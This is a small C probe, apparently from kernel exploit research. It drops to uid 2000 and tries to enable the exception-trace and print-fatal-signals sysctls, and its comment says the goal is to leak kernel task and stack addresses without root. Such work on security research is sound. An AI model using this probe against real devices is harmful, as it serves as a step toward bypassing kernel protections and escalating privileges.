/* Can uid 2000 enable /proc/sys/debug/exception-trace?
 *
 * If yes, every unhandled SIGSEGV in our own process would print
 * "task: %p task.stack: %p" with REAL addresses (plain %p) -- giving us both
 * &current->task_struct and our kernel stack base, at uid 2000, with no root and
 * no crash of the kernel.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <string.h>
#include <sys/prctl.h>
#include <unistd.h>

static void try(const char *path, const char *val)
{
    int fd = open(path, O_WRONLY);
    if (fd < 0) { printf("[et] %-40s open: %s\n", path, strerror(errno)); return; }
    ssize_t n = write(fd, val, strlen(val));
    printf("[et] %-40s write -> %zd (%s)\n", path, n, n < 0 ? strerror(errno) : "ok");
    close(fd);
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    if (setgid(2000) || setuid(2000)) { printf("[et] setuid failed\n"); return 1; }
    prctl(PR_SET_DUMPABLE, 1, 0, 0, 0);
    printf("[et] uid=%d\n", getuid());

    char b[64] = {0};
    int fd = open("/proc/sys/debug/exception-trace", O_RDONLY);
    if (fd >= 0) { read(fd, b, sizeof b - 1); close(fd); }
    printf("[et] current exception-trace = %s", b[0] ? b : "(unreadable)\n");

    try("/proc/sys/debug/exception-trace", "1\n");
    try("/proc/sys/kernel/print-fatal-signals", "1\n");

    b[0] = 0;
    fd = open("/proc/sys/debug/exception-trace", O_RDONLY);
    if (fd >= 0) { read(fd, b, sizeof b - 1); close(fd); }
    printf("[et] after: exception-trace = %s", b[0] ? b : "(unreadable)\n");
    printf("[et] done\n");
    return 0;
}
